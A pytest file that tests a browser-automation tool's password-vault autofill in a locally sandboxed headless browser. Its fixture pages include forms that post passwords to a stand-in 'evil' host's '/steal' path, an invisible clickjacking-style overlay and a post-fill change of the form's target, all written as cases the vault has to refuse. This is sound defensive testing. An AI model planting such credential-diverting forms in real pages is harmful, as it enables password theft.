"""Build 69, package B5: the vault's page script and the guarded click/submit, run in a REAL headless Edge or Chrome (on DEVBOX only; skipped
where there is none). Nothing leaves the computer: every request the browser makes is answered by the test itself (Fetch.fulfillRequest), so
the pages have an https origin of a reserved name and no certificate flag is needed. The password is a generated test value."""
from __future__ import annotations

import base64
import secrets
from types import SimpleNamespace
from urllib.parse import urlsplit

import pytest

from trigami import browser as B
from ._pro import needs_pro  # open core: these tests exercise Trigami Pro code

PW = "Tz9-" + secrets.token_hex(6)
REAL_HOST = "site.vault-test.example"
EVIL_HOST = "evil.vault-test.example"
ORIGIN_REAL = f"https://{REAL_HOST}"
FORM_OK = ('<form method="post" action="/login"><input name="u" autocomplete="username"><input type="password" name="p" autocomplete="current-password">'
           '<button type="submit">Sign in</button></form>')


def _page(body: str) -> str:
    return "<!doctype html><html><head><title>t</title></head><body>" + body + "</body></html>"


PAGES = {
    "/plain": _page(FORM_OK),
    "/xaction": _page(FORM_OK.replace('action="/login"', f'action="https://{EVIL_HOST}/steal"')),
    "/xformaction": _page(FORM_OK.replace("<button", f'<button formaction="https://{EVIL_HOST}/steal"')),
    "/get": _page(FORM_OK.replace('method="post"', 'method="get"')),
    "/signup": _page('<form method="post" action="/s"><input name="u" autocomplete="username"><input type="password" name="a" autocomplete="new-password">'
                     '<input type="password" name="b" autocomplete="new-password"><button>Create</button></form>'),
    "/signup2": _page('<form method="post" action="/s"><input name="u"><input type="password" name="a"><input type="password" name="b"><button>Go</button></form>'),
    "/inframe": _page(f'<iframe src="https://{REAL_HOST}/plain" width="400" height="300"></iframe>'),
    "/overlay": _page(FORM_OK + '<div style="position:fixed;left:0;top:0;width:100%;height:100%;background:rgba(0,0,0,0)"></div>'),
    "/userstep": _page('<form method="post" action="/next"><input type="email" name="e" autocomplete="username"><button>Next</button></form>'),
    "/otp": _page('<form method="post" action="/otp"><input name="code" autocomplete="one-time-code"><button>Verify</button></form>'),
    "/otpsplit": _page('<form method="post" action="/otp">' + "".join(f'<input name="d{i}" maxlength="1" autocomplete="one-time-code">' for i in range(6))
                       + "<button>Verify</button></form>"),
    "/nopost": _page('<form action="/login"><input type="password" name="p"><button>x</button></form>'),
}


@pytest.fixture(scope="module")
def real(tmp_path_factory):
    exe = B.find_browser()
    if not exe:
        pytest.skip("needs Microsoft Edge or Chrome (headless; run on DEVBOX only)")
    b = B.Browser(exe, tmp_path_factory.mktemp("real"), "web")
    b.start()
    posted: list = []
    orig = b.cdp.handler

    def handler(ev):
        if ev.get("method") != "Fetch.requestPaused":
            return orig(ev)
        p, session = ev["params"], ev.get("sessionId") or b.sid
        u = urlsplit(p["request"]["url"])
        if u.hostname not in (REAL_HOST, EVIL_HOST):
            return b.cdp.send("Fetch.failRequest", {"requestId": p["requestId"], "errorReason": "BlockedByClient"}, session)
        if p["request"]["method"] == "POST":
            posted.append((u.hostname, u.path, p["request"].get("postData", "")))
        html = PAGES.get(u.path, "<!doctype html><title>done</title><p>ok</p>")
        b.cdp.send("Fetch.fulfillRequest", {"requestId": p["requestId"], "responseCode": 200, "body": base64.b64encode(html.encode()).decode(),
                                            "responseHeaders": [{"name": "Content-Type", "value": "text/html"}]}, session)
    b.cdp.handler = handler
    yield SimpleNamespace(b=b, posted=posted)
    b.close()


def _open(real, path):
    real.posted.clear()
    real.b.goto(f"https://{REAL_HOST}{path}")
    return real.b.snapshot()


@needs_pro
def test_REAL_a_plain_sign_in_is_filled_then_the_pre_fill_submit_still_posts(real):
    snap = _open(real, "/plain")
    assert real.b.vault_origin() == ORIGIN_REAL
    res = real.b.vault_fill(ORIGIN_REAL, "sign_in", "sam", PW, "")
    assert res["ok"] is True and res["filled"] == ["username", "password"], res
    assert real.b.evaluate("document.querySelector('[name=p]').value") == PW and real.b.evaluate("document.querySelector('[name=u]').value") == "sam"
    ctl = snap["controls"][0]
    real.b.click_tag(f"c{ctl['n']}", ctl["sig"])       # from the snapshot taken BEFORE the fill: must post, not 'changed' and not 'blocked'
    assert [(h, p) for h, p, _ in real.posted] == [(REAL_HOST, "/login")] and PW in real.posted[0][2]
    assert real.b.filled and all(v == ORIGIN_REAL for v in real.b.filled.values())


@pytest.mark.parametrize("path,reason", [("/xaction", "cross_site"), ("/xformaction", "cross_site"), ("/get", "get_form"), ("/signup", "signup"),
                                         ("/signup2", "signup"), ("/inframe", "frame"), ("/overlay", "ambiguous"), ("/nopost", "get_form")])
def test_REAL_refusals_fill_nothing(real, path, reason):
    _open(real, path)
    res = real.b.vault_fill(ORIGIN_REAL, "sign_in", "sam", PW, "")
    assert res["ok"] is False and res["reason"] == reason, (path, res)
    if path != "/inframe":
        assert real.b.evaluate("Array.from(document.querySelectorAll('input')).map(e => e.value).join('')") == ""


def test_REAL_username_step_and_one_time_codes(real):
    _open(real, "/userstep")
    assert real.b.vault_fill(ORIGIN_REAL, "sign_in", "sam@example.org", "", "")["filled"] == ["username"]
    _open(real, "/otp")
    assert real.b.vault_fill(ORIGIN_REAL, "code", "", "", "123456")["filled"] == ["code"]
    assert real.b.evaluate("document.querySelector('[name=code]').value") == "123456"
    _open(real, "/otpsplit")
    assert real.b.vault_fill(ORIGIN_REAL, "code", "", "", "123456")["reason"] == "no_code"


@needs_pro
def test_REAL_a_form_changed_to_another_origin_after_the_fill_is_blocked(real):
    snap = _open(real, "/plain")
    assert real.b.vault_fill(ORIGIN_REAL, "sign_in", "sam", PW, "")["ok"] is True
    real.b.evaluate(f"document.forms[0].setAttribute('action', 'http://{REAL_HOST}/login'); 1")   # same host, other scheme: the sig is unchanged, the origin is not
    ctl = snap["controls"][0]
    with pytest.raises(B.BrowserError, match="another website"):
        real.b.click_tag(f"c{ctl['n']}", ctl["sig"])
    assert real.posted == []


def test_REAL_a_filled_page_cannot_be_photographed_and_the_origin_is_the_browsers_own(real):
    _open(real, "/plain")
    assert real.b.screenshot()[0][:4] == b"\x89PNG"
    real.b.vault_fill(ORIGIN_REAL, "sign_in", "sam", PW, "")
    with pytest.raises(B.BrowserError, match="saved sign-in"):
        real.b.screenshot()
    assert real.b.vault_fill("https://other.vault-test.example", "sign_in", "sam", PW, "")["reason"] == "changed"
